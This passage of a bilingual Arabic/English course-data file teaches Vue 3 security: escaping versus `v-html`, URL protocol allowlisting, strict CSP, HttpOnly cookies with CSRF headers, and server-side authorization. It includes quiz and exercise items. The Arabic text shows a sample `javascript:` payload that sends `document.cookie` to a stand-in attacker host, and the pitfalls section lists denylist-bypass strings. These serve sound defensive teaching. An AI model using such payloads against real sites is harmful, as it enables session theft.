        ],
        optionsEn: [
          "Paste a real developer JWT token so test payloads look authentic",
          "Commit production API keys in `.env.test` so CI tests pass",
          "Use purely synthetic placeholder fixtures with zero real secrets or PII, and back them up with real backend authorization tests",
          "Skip testing `401` and `403` UI error states because auth belongs only on the server",
        ],
        answer: 2,
        explanationAr:
          "الأسرار والبيانات الحقيقية لا تدخل الشيفرة أو الاختبارات أبدًا؛ نستخدم بيانات وهمية صريحة ونغطي حالات `401`/`403` في الواجهة بالتوازي مع اختبارات تفويض فعلية على الخادم.",
        explanationEn:
          "Real credentials and PII never belong in fixtures or repositories; use synthetic placeholders, verify `401`/`403` UI handling, and enforce real authorization tests on the backend.",
      },
    ],
  },
  {
    slug: "vue-security-best-practices",
    titleAr: "أمن تطبيقات Vue 3 (`XSS` و`CSP` و`CSRF` والمصادقة)",
    titleEn: "Security best practices in Vue 3: `XSS`, `CSP`, `CSRF`, and authentication",
    summaryAr:
      "دليل أمني هندسي غير قابل للتفاوض لتطبيقات Vue 3 الإنتاجية: كيف يحمي التهريب التلقائي (`{{ }}` وربط السمات) من البرمجة عبر المواقع (XSS) ولماذا يشكّل `v-html` واستخدام مترجم القوالب وقت التشغيل خطرًا حرجًا، وتحصين الروابط الديناميكية (`:href`/`:src`) بقائمة بروتوكولات مسموح بها ضد `javascript:`، وضبط سياسة أمان المحتوى (CSP) بدون `'unsafe-inline'` أو `'unsafe-eval'`، وبناء مصادقة آمنة بملفات تعريف ارتباط `HttpOnly` مع حماية CSRF، وتأكيد فرض التفويض على الخادم دائمًا.",
    summaryEn:
      "A non-negotiable security engineering guide for production Vue 3 apps: automatic HTML/attribute escaping vs `v-html` and runtime template-compilation XSS hazards, strict URL scheme allowlisting against `javascript:` and `data:` injection, Content Security Policy (CSP) without `'unsafe-inline'` or `'unsafe-eval'`, `HttpOnly` cookie sessions paired with CSRF protection vs `localStorage` JWT risks, and backend-enforced authorization.",
    duration: "115 دقيقة",
    source: "https://vuejs.org/guide/best-practices/security.html",
    prerequisitesAr: [
      "إتقان قوالب Vue 3 وربط السمات الديناميكي (`v-bind`) وVue Router 4 واستدعاءات الـ API.",
      "إلمام بأساسيات بروتوكول HTTP وترويسات الاستجابة وملفات تعريف الارتباط (Cookies) وسياسة نفس الأصل (Same-Origin Policy).",
    ],
    prerequisitesEn: [
      "Proficiency with Vue 3 templates, dynamic attribute bindings (`v-bind`), Vue Router 4, and HTTP API clients.",
      "Foundational knowledge of HTTP headers, cookies, and the browser Same-Origin Policy.",
    ],
    objectivesAr: [
      "شرح كيف يحمي Vue 3 تلقائيًا من ثغرات XSS في النصوص والسمات، ولماذا يُعَدّ `v-html` أو تمرير مدخلات المستخدم كقالب Vue ثغرة XSS فورية.",
      "كتابة دالة تحقق صارمة بقائمة بيضاء للبروتوكولات (`https:`, `http:`, `mailto:`) لتأمين الروابط الديناميكية `:href` و`:src` ضد حقن `javascript:` و`data:`.",
      "تطبيق سياسة أمان المحتوى (Content Security Policy — CSP) الصارمة بدون `'unsafe-inline'` و`'unsafe-eval'` بالاستفادة من قوالب SFC المُصرَّفة مسبقًا في Vite.",
      "تصميم طبقة مصادقة آمنة تعتمد على ملفات تعريف ارتباط `HttpOnly` + `Secure` + `SameSite` مع رموز حماية CSRF بدل تخزين رموز الجلسة في `localStorage`.",
      "تطبيق مبدأ الدفاع المتعمّق (Defense in Depth): التحقق من المدخلات والتفويض على الخادم في كل طلب، ومنع تسريب الأسرار في حزمة المتصفح (`VITE_*`).",
    ],
    objectivesEn: [
      "Explain how Vue 3 auto-escapes interpolations and attributes, and why raw `v-html` or runtime user-supplied templates cause immediate XSS.",
      "Implement strict URL scheme allowlisting (`https:`, `http:`, `mailto:`) to neutralize `javascript:` and `data:` links on dynamic `:href`/`:src` bindings.",
      "Deploy strict Content Security Policy (CSP) headers without `'unsafe-inline'` or `'unsafe-eval'` leveraging Vite-precompiled SFC templates.",
      "Architect browser authentication with `HttpOnly`, `Secure`, `SameSite` session cookies plus CSRF token headers rather than storing bearer tokens in `localStorage`.",
      "Apply defense in depth: enforce input validation and authorization strictly on the server and never expose secrets through `VITE_*` client env variables.",
    ],
    explanationAr: [
      "يوفّر Vue 3 خط دفاع أول ممتاز ضد **ثغرات البرمجة عبر المواقع (Cross-Site Scripting — XSS)** لأن تعبير الاستيفاء `{{ userText }}` يكتب القيمة كعقدة نصية (`textContent`) ويهرب محارف HTML الخاصة، كما يضبط ربط السمات الديناميكي القيم بأمان عبر واجهة DOM. لكن هذه الحماية تنهار فورًا في ثلاث حالات شائعة يجب على كل مهندس Vue الانتباه لها: استخدام التوجيه **`v-html`** مع محتوى غير موثوق، وتمرير مدخلات المستخدم إلى **مصرّف القوالب وقت التشغيل (Runtime Template Compiler)**، وربط روابط يتحكم فيها المستخدم بسمة **`:href`** أو **`:src`** دون فحص البروتوكول.",
      "حتى بدون `v-html`، إذا قبل التطبيق رابط موقع شخصي من المستخدم وربطه مباشرةً بـ `<a :href=\"user.website\">`، فإن إدخال سلسلة مثل `javascript:fetch('https://attacker.test/?c='+document.cookie)` سينفّذ شيفرة JavaScript خبيثة فور نقر الضحية على الرابط! لأن `javascript:` بروتوكول URL صالح لا يُعتبر محرف HTML ليهرّبه Vue. لذلك يجب دائمًا تحليل كل رابط خارجي باستخدام `new URL(...)` والسماح حصرًا ببروتوكولات آمنة محددة مسبقًا (`https:` و`http:` و`mailto:`).",
      "للحد من أثر أي ثغرة XSS محتملة عبر الدفاع المتعمّق، تُعدّ **سياسة أمان المحتوى (Content Security Policy — CSP)** طبقة حماية أساسية يفرضها الخادم عبر ترويسة HTTP. ميزة Vue 3 مع Vite (Single-File Components) أن جميع القوالب تُصرَّف إلى دوال JavaScript وقت البناء (Build Time)؛ أي أن التطبيق **لا يحتاج أبدًا** إلى `'unsafe-eval'` لتشغيل Vue! وبذلك يمكنك فرض سياسة CSP صارمة تمنع السكربتات المضمّنة (`'unsafe-inline'`) وتقيّد مصادر الشيفرة بـ `'self'` أو `nonce` فريد لكل طلب.",
      "أما على مستوى **المصادقة والجلسات والتفويض**، فتخزين رموز JWT في `localStorage` يجعلها مكشوفة لأي سكربت XSS أو إضافة متصفح خبيثة؛ النهج الأكثر أمانًا لتطبيقات الويب هو **ملفات تعريف ارتباط الجلسة (Session Cookies)** بسمات `HttpOnly` (غير مقروءة من JavaScript) و`Secure` (عبر HTTPS فقط) و`SameSite=Lax` أو `Strict`، مع حماية **CSRF** (ترويسة مخصّصة مثل `X-CSRFToken` مقترنة بـ cookie أو توقيع الخادم في طلبات التعديل `POST`/`PUT`/`PATCH`/`DELETE`). وفوق ذلك كله: **الخادم وحده هو من يفرض المصادقة والتفويض والتحقق من المدخلات**؛ كل متغير بيئة يبدأ بـ `VITE_` يُدمج علنًا في حزمة المتصفح ولا يصلح أبدًا لأي مفتاح سري.",
    ],
    explanationEn: [
      "Vue 3 delivers strong baseline protection against **Cross-Site Scripting (XSS)**: moustache interpolation `{{ userText }}` sets `textContent` rather than parsing HTML, and dynamic attribute bindings write safely through DOM APIs. However, that safety guarantee breaks immediately in three well-known ways: rendering untrusted content with **`v-html`**, feeding user input into Vue's **runtime template compiler**, or binding untrusted URLs directly to **`:href`** / **`:src`** without protocol validation.",
      "Even without `v-html`, binding `<a :href=\"user.website\">` to an unvalidated string allows an attacker to submit `javascript:...`—which executes arbitrary JavaScript the instant a victim clicks the link because Vue's attribute escaping does not strip executable URL schemes. Always parse user-supplied URLs via `new URL(...)` and enforce a strict protocol allowlist (`https:`, `http:`, `mailto:`).",
      "As defense in depth, **Content Security Policy (CSP)** restricts which scripts the browser may execute even if an injection occurs. Because Vite precompiles Vue 3 Single-File Components into plain render functions at build time, production Vue apps **never require `'unsafe-eval'`** and can run under a strict CSP disallowing `'unsafe-inline'` in favor of `'self'` and per-request nonces.",
      "For **authentication, CSRF, and authorization**, storing bearer tokens in `localStorage` exposes credentials to any XSS script. Production web apps should prefer **`HttpOnly`, `Secure`, `SameSite=Lax` (or `Strict`) session cookies** paired with **CSRF protection** (such as an `X-CSRFToken` header on state-changing `POST`/`PUT`/`PATCH`/`DELETE` requests). Above all, **the server must enforce every input validation and authorization check**, and secrets must never enter `VITE_*` client environment variables.",
    ],
    sections: [
      {
        title: {
          ar: "التهريب التلقائي مقابل مخاطر `v-html` وخطر حقن الروابط `javascript:`",
          en: "Auto-escaping vs `v-html` hazards and `javascript:` URL allowlisting",
        },
        paragraphs: {
          ar: [
            "القاعدة الأولى في قوالب Vue: استعمل `{{ value }}` افتراضيًا ولا تستخدم `v-html` إطلاقًا مع نص غير موثوق. إذا كان لديك حالة عمل حتمية تتطلب عرض HTML غني (مثل مقالة محرّرة بـ Markdown من مستخدم)، فيجب تعقيمها أولًا عبر مكتبة تعقيم متخصّصة ومُحدَّثة مثل **DOMPurify** (يفضّل التعقيم على الخادم عند الحفظ **وأيضًا** قبل العرض كدفاع متعمّق) مع قائمة وسوم وسمات محدودة جدًا. وتجنب كليًا حقن مدخلات المستخدم في `<template>` أو `app.mount()` على HTML ديناميكي يولّده الخادم من مدخلات المستخدم.",
            "القاعدة الثانية: مرّر كل رابط خارجي قادم من المستخدم أو قاعدة البيانات عبر دالة `toSafeHttpUrl()` تتحقق من `parsed.protocol` ضد قائمة بيضاء صارمة (`https:`, `http:`)، وتضيف `rel=\"noopener noreferrer\"` عند استخدام `target=\"_blank\"` لمنع استغلال `window.opener`.",
          ],
          en: [
            "Rule one in Vue templates: default to `{{ value }}` and never pass untrusted input to `v-html`. If a business requirement truly demands rich HTML (such as user-authored Markdown), sanitize it with a battle-tested HTML sanitizer like **DOMPurify** using a restrictive tag/attribute profile (ideally both server-side and client-side as defense in depth). Never interpolate user input into Vue templates compiled at runtime.",
            "Rule two: route every dynamic `:href` or `:src` from untrusted data through a strict `toSafeExternalUrl()` allowlist checking `parsed.protocol` (`https:` or `http:`), and pair `target=\"_blank\"` with `rel=\"noopener noreferrer\"`.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<script setup lang="ts">
import { computed } from "vue";

interface ResourceCardProps {
  title: string;
  description: string;
  rawWebsiteUrl: string;
}

const { title, description, rawWebsiteUrl } = defineProps<ResourceCardProps>();

const ALLOWED_PROTOCOLS = new Set(["https:", "http:"]);

/**
 * Allows ONLY explicit http(s) URLs; rejects javascript:, data:, vbscript:,
 * whitespace obfuscation, and malformed inputs.
 */
function toSafeExternalUrl(raw: string): string | null {
  const trimmed = raw.trim();
  if (!trimmed) return null;
  try {
    const parsed = new URL(trimmed);
    if (!ALLOWED_PROTOCOLS.has(parsed.protocol)) {
      return null;
    }
    return parsed.toString();
  } catch {
    return null;
  }
}

const safeWebsiteUrl = computed(() => toSafeExternalUrl(rawWebsiteUrl));
</script>

<template>
  <article class="resource-card">
    <!-- Auto-escaped by Vue: <script> or <img onerror=...> renders as inert text -->
    <h3>{{ title }}</h3>
    <p>{{ description }}</p>

    <a
      v-if="safeWebsiteUrl"
      :href="safeWebsiteUrl"
      target="_blank"
      rel="noopener noreferrer"
    >
      Visit External Resource
    </a>
    <span v-else class="invalid-url">External link unavailable</span>
  </article>
</template>`,
          explanation: {
            ar: "يحمي المكوّن النص عبر `{{ }}` التلقائي، ويفحص الرابط الديناميكي بـ `new URL()` مقابل قائمة بيضاء `https:`/`http:` فقط لرفض `javascript:` و`data:` بأي تنسيق.",
            en: "Relies on Vue's automatic text escaping for `title`/`description`, validates `:href` via `new URL()` against an explicit `https:`/`http:` allowlist, and enforces `rel=\"noopener noreferrer\"`.",
          },
          expectedOutput:
            "Renders safe `https://vuejs.org` links with `noopener noreferrer`, while neutralizing `javascript:alert(1)` and `data:text/html,...` into inert fallback text.",
        },
      },
      {
        title: {
          ar: "سياسة أمان المحتوى (`CSP`) الصارمة بدون `'unsafe-inline'` و`'unsafe-eval'`",
          en: "Strict Content Security Policy (`CSP`) without `'unsafe-inline'` or `'unsafe-eval'`",
        },
        paragraphs: {
          ar: [
            "تُرسل ترويسة **Content-Security-Policy (CSP)** من خادم الويب أو البوابة العكسية (Nginx / Cloudflare / Django / Nuxt Nitro) لتخبر المتصفح بالمصادر الموثوقة فقط لتحميل وتنفيذ السكربتات والأنماط والاتصالات. استخدام حزمة Vue الإنتاجية المُصرَّفة مسبقًا (`vue.runtime.esm-bundler.js` — الافتراضي في Vite) يغنيك تمامًا عن `'unsafe-eval'` لأن القوالب لا تُترجم عبر `new Function()` في المتصفح.",
            "احرص كذلك على استبعاد `'unsafe-inline'` من `script-src`؛ استبدلها بـ `'self'` مع `nonce-<random>` يولّده الخادم لكل استجابة (عند وجود سكربت إماهة SSR)، وأضف `object-src 'none'` و`base-uri 'self'` و`frame-ancestors 'none'` للحماية من هجمات النقر المخفي (Clickjacking) واختطاف `<base>`.",
          ],
          en: [
            "Delivered as an HTTP response header from your reverse proxy or backend (Nginx, Django, Nuxt Nitro), **Content-Security-Policy (CSP)** instructs the browser which origins may execute scripts, load assets, or connect via `fetch`. Because Vite uses Vue's runtime-only build (`vue.runtime.esm-bundler.js`) with build-time template compilation, Vue 3 **does not need `'unsafe-eval'`**.",
            "Avoid `'unsafe-inline'` in `script-src` as well: restrict scripts to `'self'` (plus a per-request cryptographic `'nonce-...'` if serving inline SSR hydration scripts), and harden the policy with `object-src 'none'`, `base-uri 'self'`, and `frame-ancestors 'none'` to mitigate clickjacking and base-tag hijacking.",
          ],
        },
        code: {
          language: "typescript",
          snippet: `// server/security-headers.ts — Strict CSP header builder for a Vite-built Vue 3 app
import crypto from "node:crypto";

export function createSecurityHeaders(apiOrigin: string): {
  nonce: string;
  headers: Record<string, string>;
} {
  // Cryptographically random per-request nonce (NEVER hardcode or reuse across requests)
  const nonce = crypto.randomBytes(16).toString("base64");

  const cspDirectives = [
    "default-src 'self'",
    // No 'unsafe-inline' and no 'unsafe-eval' (Vite precompiles Vue SFC templates)
    \`script-src 'self' 'nonce-\${nonce}'\`,
    "style-src 'self'",
    "img-src 'self' data: https:",
    \`connect-src 'self' \${apiOrigin}\`,
    "font-src 'self'",
    "object-src 'none'",
    "base-uri 'self'",
    "form-action 'self'",
    "frame-ancestors 'none'",
    "upgrade-insecure-requests",
  ];

  return {
    nonce,
    headers: {
      "Content-Security-Policy": cspDirectives.join("; "),
      "X-Content-Type-Options": "nosniff",
      "Referrer-Policy": "strict-origin-when-cross-origin",
      "Permissions-Policy": "camera=(), microphone=(), geolocation=()",
    },
  };
}`,
          explanation: {
            ar: "يبني المثال ترويسة CSP صارمة لكل طلب بـ `nonce` عشوائي آمن، خالية تمامًا من `'unsafe-inline'` و`'unsafe-eval'`، مع ترويسات أمان مكمّلة ضد Clickjacking وMIME Sniffing.",
            en: "Builds a strict per-request CSP header using a fresh cryptographic nonce without `'unsafe-inline'` or `'unsafe-eval'`, paired with `nosniff`, `Referrer-Policy`, and `frame-ancestors 'none'`.",
          },
          expectedOutput:
            "Browser blocks any injected inline `<script>` or `eval()` call and allows only precompiled same-origin Vite chunks plus the per-request nonced bootstrap script.",
        },
        table: {
          title: {
            ar: "مقارنة استراتيجيات تخزين جلسة المصادقة في تطبيقات Vue 3",
            en: "Comparison of browser authentication storage strategies in Vue 3 apps",
          },
          headers: {
            ar: ["الاستراتيجية", "مقاومة XSS", "مقاومة CSRF", "التوصية الإنتاجية"],
            en: ["Strategy", "XSS resistance", "CSRF resistance", "Production recommendation"],
          },
          rows: [
            {
              cellsAr: [
                "`HttpOnly` + `Secure` + `SameSite=Lax` Cookie + ترويسة CSRF",
                "مرتفعة (لا يمكن لـ JS قراءة الكوكي)",
                "مرتفعة (عبر `SameSite` وترويسة `X-CSRFToken`)",
                "الخيار الموصى به لتطبيقات الويب والمشاريع مع Django / BFF",
              ],
              cellsEn: [
                "`HttpOnly` + `Secure` + `SameSite=Lax` Cookie + CSRF header",
                "High (unreadable by browser JS)",
                "High (`SameSite` + `X-CSRFToken` verification)",
                "Recommended default for web apps with Django / BFF backends",
              ],
            },
            {
              cellsAr: [
                "JWT في `localStorage` أو `sessionStorage`",
                "ضعيفة (أي سكربت XSS يسرق الرمز فورًا)",
                "مرتفعة (لا يُرسل تلقائيًا)",
                "غير موصى به لرموز الجلسة طويلة الأمد في تطبيقات الويب",
              ],
              cellsEn: [
                "JWT in `localStorage` or `sessionStorage`",
                "Weak (any XSS script exfiltrates the token instantly)",
                "High (not sent automatically)",
                "Avoid for persistent session tokens in browser web apps",
              ],
            },
            {
              cellsAr: [
                "رمز وصول قصير العمر في الذاكرة فقط + `HttpOnly` Refresh Cookie",
                "مرتفعة للـ Refresh، متوسطة للـ Access قصير العمر",
                "مرتفعة عند حماية مسار `/refresh` بـ CSRF",
                "بديل جيد لمعماريات OAuth/OIDC متعددة النطاقات",
              ],
              cellsEn: [
                "Short-lived in-memory access token + `HttpOnly` refresh cookie",
                "High for refresh token; bounded window for access token",
                "High when `/refresh` enforces CSRF protection",
                "Viable alternative for multi-origin OAuth/OIDC architectures",
              ],
            },
            {
              cellsAr: [
                "حفظ كلمة المرور أو مفتاح API في `VITE_*` أو Pinia",
                "معدومة (مكشوف في حزمة JS لكل زائر)",
                "غير ذي صلة — تسريب مباشر",
                "ممنوع قطعيًا في جميع البيئات",
              ],
              cellsEn: [
                "Embedding secrets in `VITE_*` env vars or Pinia state",
                "None (shipped in plaintext inside public JS bundle)",
                "N/A — direct secret exposure",
                "Strictly forbidden in all environments",
              ],
            },
          ],
        },
      },
      {
        title: {
          ar: "مصادقة `HttpOnly` Cookies وحماية `CSRF` في طبقة اتصال الـ API",
          en: "`HttpOnly` session cookies and `CSRF` token headers in your API client",
        },
        paragraphs: {
          ar: [
            "عند استخدام جلسات الخادم بملفات تعريف ارتباط `HttpOnly` (مثل نظام جلسات Django القياسي)، يرسل المتصفح الكوكي تلقائيًا مع الطلبات عبر خيار `credentials: 'include'` (أو `'same-origin'` عند مشاركة نفس النطاق). وبما أن المتصفح يرسل الكوكي تلقائيًا حتى لو صدر الطلب من موقع خارجي خبيث، فلا بد من تفعيل **حماية تزوير الطلبات عبر المواقع (Cross-Site Request Forgery — CSRF)**.",
            "آلية الحماية القياسية (Double-Submit Cookie / Django CSRF): يضبط الخادم كوكي جلسة `sessionid` بوسم **`HttpOnly`** (مخفي عن JS) وكوكي CSRF منفصل مثل `csrftoken` (بدون `HttpOnly` حتى تقرأه شيفرة نفس الأصل فقط). عند إرسال أي طلب تعديل (`POST`, `PUT`, `PATCH`, `DELETE`)، تقرأ طبقة الـ API قيمة `csrftoken` وتضيفها في الترويسة `X-CSRFToken`. لا يستطيع موقع خارجي قراءة كوكي نطاقك بسبب سياسة نفس الأصل، فيرفض الخادم أي طلب مزوّر بـ `403 Forbidden`.",
          ],
          en: [
            "When authenticating via server-managed `HttpOnly` session cookies (such as Django's built-in session middleware), the browser attaches the cookie automatically when `fetch` uses `credentials: 'same-origin'` (or `'include'` with explicit CORS origins, never `*`). Because browsers send cookies automatically on cross-site requests, you must pair cookie auth with **Cross-Site Request Forgery (CSRF)** defense.",
            "In the standard framework pattern (e.g., Django CSRF), the server sets `sessionid` as **`HttpOnly`** (unreadable by JS) alongside a non-`HttpOnly` `csrftoken` cookie (readable only by scripts on the same origin). On every state-mutating request (`POST`, `PUT`, `PATCH`, `DELETE`), your Vue API client reads `csrftoken` and sends it in the `X-CSRFToken` header. Cross-origin attackers cannot read your cookies under the Same-Origin Policy, so forged requests fail with `403 Forbidden`.",
          ],
        },
        code: {
          language: "typescript",
          snippet: `// src/lib/api-client.ts — Cookie-authenticated fetch wrapper with CSRF header
const MUTATING_METHODS = new Set(["POST", "PUT", "PATCH", "DELETE"]);

function readCookie(name: string): string | null {
  const prefix = \`\${encodeURIComponent(name)}=\`;
  const parts = document.cookie.split(";");
  for (const part of parts) {
    const trimmed = part.trim();
    if (trimmed.startsWith(prefix)) {
      return decodeURIComponent(trimmed.slice(prefix.length));
    }
  }
  return null;
}

export async function apiFetch<T>(path: string, init: RequestInit = {}): Promise<T> {
  const method = (init.method ?? "GET").toUpperCase();
  const headers = new Headers(init.headers);

  if (!headers.has("Accept")) {
    headers.set("Accept", "application/json");
  }

  // Attach CSRF token header on all state-changing requests
  if (MUTATING_METHODS.has(method)) {
    const csrfToken = readCookie("csrftoken");
    if (csrfToken) {
      headers.set("X-CSRFToken", csrfToken);
    }
    if (init.body && !(init.body instanceof FormData) && !headers.has("Content-Type")) {
      headers.set("Content-Type", "application/json");
    }
  }

  const response = await fetch(path, {
    ...init,
    method,
    headers,
    // Sends HttpOnly session cookie automatically on same-origin requests
    credentials: "same-origin",
  });

  if (response.status === 401) {
    throw new Error("UNAUTHENTICATED");
  }
  if (response.status === 403) {
    throw new Error("FORBIDDEN");
  }
  if (!response.ok) {
    throw new Error(\`API_ERROR_\${response.status}\`);
  }

  return (await response.json()) as T;
}`,
          explanation: {
            ar: "يرسل العميل كوكي الجلسة `HttpOnly` تلقائيًا عبر `credentials: 'same-origin'` ويرفق ترويسة `X-CSRFToken` في كل طلب تعديل دون لمس `localStorage` أو تسجيل أي رموز حساسة في `console.log`.",
            en: "Sends `HttpOnly` session cookies via `credentials: 'same-origin'`, attaches `X-CSRFToken` on mutating HTTP verbs, never touches `localStorage`, and never logs credentials or tokens.",
          },
          expectedOutput:
            "Authenticated `POST /api/v1/enrollments` includes both the `HttpOnly` session cookie and `X-CSRFToken`, passing Django CSRF validation cleanly.",
        },
      },
      {
        title: {
          ar: "التفويض المفروض على الخادم ومنع تسريب الأسرار في حزمة الواجهة",
          en: "Server-enforced authorization and keeping secrets out of client bundles",
        },
        paragraphs: {
          ar: [
            "يُخطئ الكثير من المبتدئين بالظن أن إخفاء زر «حذف دورة» بـ `v-if=\"auth.user?.role === 'admin'\"` أو منع دخول صفحة عبر `router.beforeEach` يحمي العملية. في الواقع، أي مستخدم يفتح DevTools يمكنه تزوير الدور محليًا أو إرسال `DELETE /api/v1/courses/42` مباشرةً. إخفاء العناصر في Vue يُحسّن تجربة المستخدم فقط؛ أما **التفويض الحقيقي (Authorization — التحقق من الدور وملكية المورد IDOR)** فيُفرض حتميًا على الخادم في كل نقطة نهاية، ويجب على الواجهة التعامل برشاقة مع استجابات `401` و`403`.",
            "كذلك تذكّر قاعدة متغيرات البيئة في Vite: أي متغير يبدأ بالبادئة **`VITE_`** (مثل `VITE_API_BASE_URL`) يُستبدل حرفيًا داخل حزمة JavaScript النهائية التي تُنزَّل لكل متصفح في العالم! لذلك لا تضع أبدًا `VITE_OPENAI_API_KEY` أو `VITE_DB_PASSWORD` أو `VITE_JWT_SECRET` في مشروع الواجهة؛ جميع المفاتيح السرية تبقى حصريًا على الخادم (Backend) دون استثناء.",
          ],
          en: [
            "Hiding a Delete button with `v-if=\"auth.user?.role === 'admin'\"` or gating a screen in `router.beforeEach` never secures an action: anyone can edit Pinia state in DevTools or issue `DELETE /api/v1/courses/42` directly. Frontend checks are UX hints only; **real role and object-ownership authorization (preventing IDOR) must be enforced on the backend on every endpoint**, with the Vue UI handling `401` and `403` gracefully.",
            "Likewise, remember how Vite handles environment variables: every variable prefixed with **`VITE_`** is statically inlined into the public browser bundle! Never place API secrets, signing keys, or database credentials in `VITE_*` variables—only truly public configuration (such as public API base URLs) belongs there.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<script setup lang="ts">
import { computed, ref } from "vue";
import { apiFetch } from "@/lib/api-client";

interface CurrentUser {
  id: number;
  role: "student" | "instructor" | "admin";
}

const { courseId, currentUser } = defineProps<{
  courseId: number;
  currentUser: CurrentUser | null;
}>();

const statusMessage = ref<string | null>(null);
const errorMessage = ref<string | null>(null);
const isDeleting = ref(false);

// UX hint ONLY — real permission check is enforced by the backend API
const canShowDeleteControl = computed(
  () => currentUser?.role === "admin" || currentUser?.role === "instructor",
);

async function deleteCourse(): Promise<void> {
  errorMessage.value = null;
  statusMessage.value = null;
  isDeleting.value = true;
  try {
    await apiFetch<{ deleted: boolean }>(\`/api/v1/courses/\${courseId}\`, {
      method: "DELETE",
    });
    statusMessage.value = "Course deleted.";
  } catch (err) {
    if (err instanceof Error && err.message === "FORBIDDEN") {
      errorMessage.value = "Server denied permission to delete this course.";
    } else if (err instanceof Error && err.message === "UNAUTHENTICATED") {
      errorMessage.value = "Please sign in again to continue.";
    } else {
      errorMessage.value = "Could not complete the request. Please try again.";
    }
  } finally {
    isDeleting.value = false;
  }
}
</script>

<template>
  <section>
    <button
      v-if="canShowDeleteControl"
      type="button"
      :disabled="isDeleting"
      @click="deleteCourse"
    >
      {{ isDeleting ? "Deleting..." : "Delete Course" }}
    </button>
    <p v-if="statusMessage" role="status">{{ statusMessage }}</p>
    <p v-if="errorMessage" role="alert">{{ errorMessage }}</p>
  </section>
</template>`,
          explanation: {
            ar: "يوضح المكوّن أن شرط `v-if` مجرد تحسين لتجربة المستخدم، بينما تفرض نقطة `DELETE /api/v1/courses/:id` الصلاحية على الخادم وتتعامل الواجهة مع `401` و`403` برسائل واضحة دون كشف تفاصيل داخلية.",
            en: "Treats `v-if` purely as a UX hint while delegating real authorization to `DELETE /api/v1/courses/:id` and gracefully handling `401`/`403` without leaking internal stack details.",
          },
          expectedOutput:
            "Shows the button only for instructors/admins, sends `DELETE` with `HttpOnly` cookie + `X-CSRFToken`, and renders an accessible alert if the server returns `403 Forbidden`.",
        },
        callout: {
          kind: "security",
          title: {
            ar: "قائمة التحقق الأمنية غير القابلة للتفاوض قبل نشر أي تطبيق Vue 3",
            en: "Non-negotiable pre-deployment Vue 3 security checklist",
          },
          body: {
            ar: "1) صفر استخدام غير معقّم لـ `v-html` وصفر تمرير لمدخلات المستخدم إلى مترجم القوالب. 2) فحص جميع الروابط الديناميكية (`:href`/`:src`) بقائمة بروتوكولات بيضاء (`https:`, `http:`). 3) ترويسة CSP إنتاجية بدون `'unsafe-inline'` أو `'unsafe-eval'`. 4) جلسات `HttpOnly` + `Secure` + `SameSite` مع حماية CSRF بدل `localStorage`. 5) تفويض وتحقق مدخلات صارم على الخادم في كل نقطة نهاية، وصفر أسرار في متغيرات `VITE_*` أو سجلات `console`.",
            en: "1) Zero unsanitized `v-html` and zero user-controlled runtime templates. 2) Strict protocol allowlist (`https:`, `http:`) on every untrusted `:href`/`:src`. 3) Production CSP without `'unsafe-inline'` or `'unsafe-eval'`. 4) `HttpOnly` + `Secure` + `SameSite` session cookies paired with CSRF headers instead of `localStorage` tokens. 5) Server-enforced validation and authorization on every endpoint, and zero secrets in `VITE_*` variables or client logs.",
          },
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "تخزين رموز الجلسة (`access_token` / JWT) في `localStorage` بدعوى البساطة",
          en: "Storing session JWTs in `localStorage` for convenience",
        },
        body: {
          ar: "أي ثغرة XSS واحدة في تطبيقك — أو حتى في حزمة طرف ثالث (Third-Party Script) — تستطيع قراءة `localStorage.getItem('token')` وإرسال جلسة المستخدم إلى خادم المهاجم في سطر واحد! استخدم كوكيز جلسة `HttpOnly` + `Secure` + `SameSite` مع ترويسة CSRF لتكون رموز المصادقة خارج متناول JavaScript كليًا.",
          en: "Any single XSS bug—or compromised third-party dependency—can call `localStorage.getItem('token')` and exfiltrate the user's session in one line. Use `HttpOnly` + `Secure` + `SameSite` session cookies paired with CSRF headers so JavaScript can never read the session credential.",
        },
      },
      {
        kind: "warning",
        title: {
          ar: "استخدام قائمة سوداء مثل `!url.startsWith('javascript:')` لتصفية الروابط",
          en: "Using a denylist like `!url.startsWith('javascript:')` to sanitize URLs",
        },
        body: {
          ar: "القوائم السوداء سهلة التجاوز جدًا: سلاسل مثل `  JaVaScRiPt:alert(1)` أو `\\tjavascript:alert(1)` أو `data:text/html,...` تتجاوز `startsWith('javascript:')` وتُنفَّذ في المتصفح! استخدم دائمًا محلل `new URL()` مع **قائمة بيضاء صريحة (Allowlist)** للبروتوكولات المسموح بها فقط (`https:`, `http:`, `mailto:`).",
          en: "Denylists are trivially bypassed with uppercase (`JaVaScRiPt:`), leading whitespace/tabs (`\\tjavascript:`), or `data:` URLs. Always parse with `new URL()` and enforce an explicit protocol **allowlist** (`https:`, `http:`, `mailto:`).",
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "تمرين 1: بناء دالة ومكوّن رابط آمن يحمي من `javascript:` و`data:` وTabnabbing",
          en: "Exercise 1: Build a hardened external link helper and Vue component",
        },
        prompt: {
          ar: "اكتب دالة `sanitizeLinkUrl(raw: string): string | null` ومكوّن `SafeExternalLink.vue` يقبل `href` و`label`، ويسمح فقط بروابط `https:` و`mailto:` (ويرفض `http:` و`javascript:` و`data:` وأي نص تالف)، ويعرض `<a>` بـ `rel=\"noopener noreferrer\"` للروابط الصالحة أو `<span>` غير قابل للنقر للروابط المرفوضة.",
          en: "Write `sanitizeLinkUrl(raw: string): string | null` and `SafeExternalLink.vue` accepting `href` and `label`, allowing ONLY `https:` and `mailto:` (rejecting `http:`, `javascript:`, `data:`, and malformed inputs), rendering `<a rel=\"noopener noreferrer\">` when valid or a plain `<span>` otherwise.",
        },
        requirements: {
          ar: [
            "استخدم `new URL(raw.trim())` مع `Set(['https:', 'mailto:'])` كقائمة بيضاء.",
            "لا تستخدم `v-html` ولا قوائم سوداء بالبحث النصي.",
            "أضف `target=\"_blank\"` و`rel=\"noopener noreferrer\"` فقط للروابط من نوع `https:`.",
          ],
          en: [
            "Parse with `new URL(raw.trim())` against an explicit `Set(['https:', 'mailto:'])` allowlist.",
            "Avoid `v-html` and string-based denylist checks.",
            "Apply `target=\"_blank\"` and `rel=\"noopener noreferrer\"` for `https:` links.",
          ],
        },
        hint: {
          ar: "في `mailto:` لا داعي لفتح تبويب جديد بـ `target=\"_blank\"`؛ افحص `parsed.protocol === 'https:'` لتحديد ما إذا كان الرابط يفتح في تبويب خارجي.",
